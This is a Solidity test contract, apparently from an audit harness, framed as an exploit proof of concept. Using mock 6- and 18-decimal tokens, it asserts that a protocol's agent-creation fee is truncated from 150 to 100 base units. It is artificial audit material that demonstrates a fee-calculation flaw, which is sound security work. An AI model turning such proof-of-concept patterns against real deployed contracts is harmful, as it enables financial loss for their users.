// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9118_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xBAD);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC20 token6 = new MockERC20();
        MockERC20 token18 = new MockERC20();
        _measureToken(address(token6));
        _measureToken(address(token18));

        blueprint.addPaymentAddress(address(token6));
        blueprint.addPaymentAddress(address(token18));
        blueprint.setCreateAgentTokenCost(address(token6), 150);
        blueprint.setCreateAgentTokenCost(address(token18), 150);

        token6.mint(attacker, 1000e6);
        token18.mint(attacker, 1000e18);
        vm.startPrank(attacker);
        token6.approve(address(blueprint), type(uint256).max);
        token18.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        bytes32 pid6 = keccak256("proj6");
        bytes32 pid18 = keccak256("proj18");
        vm.startPrank(attacker);
        blueprint.createAgentWithToken(pid6, "proposal6", address(0), "server", address(token6));
        blueprint.createAgentWithToken(pid18, "proposal18", address(0), "server", address(token18));
        vm.stopPrank();

        address fee = blueprint.feeCollectionWalletAddress();
        uint256 collected6 = token6.balanceOf(fee);
        uint256 collected18 = token18.balanceOf(fee);

        // Claimed truncation: 150 -> 100 base units for both tokens.
        assertEq(collected6, 100, "expected truncated fee of 100 for 6-dec token");
        assertEq(collected18, 100, "expected truncated fee of 100 for 18-dec token");
    }
}
